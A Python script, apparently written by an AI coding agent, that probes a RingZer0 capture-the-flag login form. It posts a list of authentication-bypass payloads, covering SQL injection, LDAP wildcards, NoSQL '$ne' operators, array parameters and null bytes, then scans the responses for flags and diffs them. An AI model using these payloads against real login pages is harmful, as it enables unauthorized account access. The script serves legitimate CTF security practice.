#!/usr/bin/env python3
import difflib
import re
from pathlib import Path
from urllib.parse import urlencode
from urllib.request import Request, urlopen

BASE = "http://challenges.ringzer0ctf.com:10308/"
OUT = Path(__file__).resolve().parent / "post_probe"
OUT.mkdir(exist_ok=True)

CASES = [
    ("blank", "", ""),
    ("guest_guest", "guest", "guest"),
    ("user_user", "user", "user"),
    ("admin_wrong", "admin", "wrong"),
    ("single_quote", "'", "'"),
    ("sql_comment", "' or '1'='1' -- ", "x"),
    ("ldap_any_user", "*", "*"),
    ("ldap_admin_anypass", "admin", "*"),
    ("jsonish_ne", '{"$ne":null}', '{"$ne":null}'),
    ("arrayish", "admin[]", "x[]"),
    ("nullbyte_admin", "admin%00", "x"),
]


def html_to_text(html):
    html = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", html)
    text = re.sub(r"(?s)<[^>]+>", " ", html)
    return re.sub(r"\s+", " ", text).strip()


def post(username, password):
    data = urlencode({"username": username, "password": password}).encode()
    req = Request(BASE, data=data, headers={"User-Agent": "codex-ctf-probe/1.0"})
    with urlopen(req, timeout=15) as resp:
        body = resp.read().decode("utf-8", errors="replace")
        return resp.status, dict(resp.headers.items()), body


def main():
    summaries = []
    bodies = {}
    for name, username, password in CASES:
        try:
            status, headers, body = post(username, password)
        except Exception as exc:
            summaries.append((name, f"ERROR {exc}", ""))
            continue
        bodies[name] = body
        (OUT / f"{name}.html").write_text(body, encoding="utf-8", errors="replace")
        text = html_to_text(body)
        summaries.append((name, f"{status} len={len(body)}", text[:500]))
        print(f"=== {name} ===")
        print(f"status={status} len={len(body)}")
        print(text[:1000])
        for flag in re.findall(r"FLAG-[A-Za-z0-9_{}@!#%:;.,+=/\\-]+", body):
            print(f"FLAG-HIT {flag}")

    (OUT / "summary.txt").write_text(
        "\n".join(f"{name}\t{meta}\t{text}" for name, meta, text in summaries) + "\n",
        encoding="utf-8",
    )
    if "blank" in bodies:
        base = html_to_text(bodies["blank"])
        for name, body in bodies.items():
            if name == "blank":
                continue
            text = html_to_text(body)
            if text != base:
                diff = "\n".join(difflib.unified_diff(base.split(), text.split(), n=5))
                (OUT / f"diff_blank_{name}.txt").write_text(diff, encoding="utf-8")


if __name__ == "__main__":
    main()
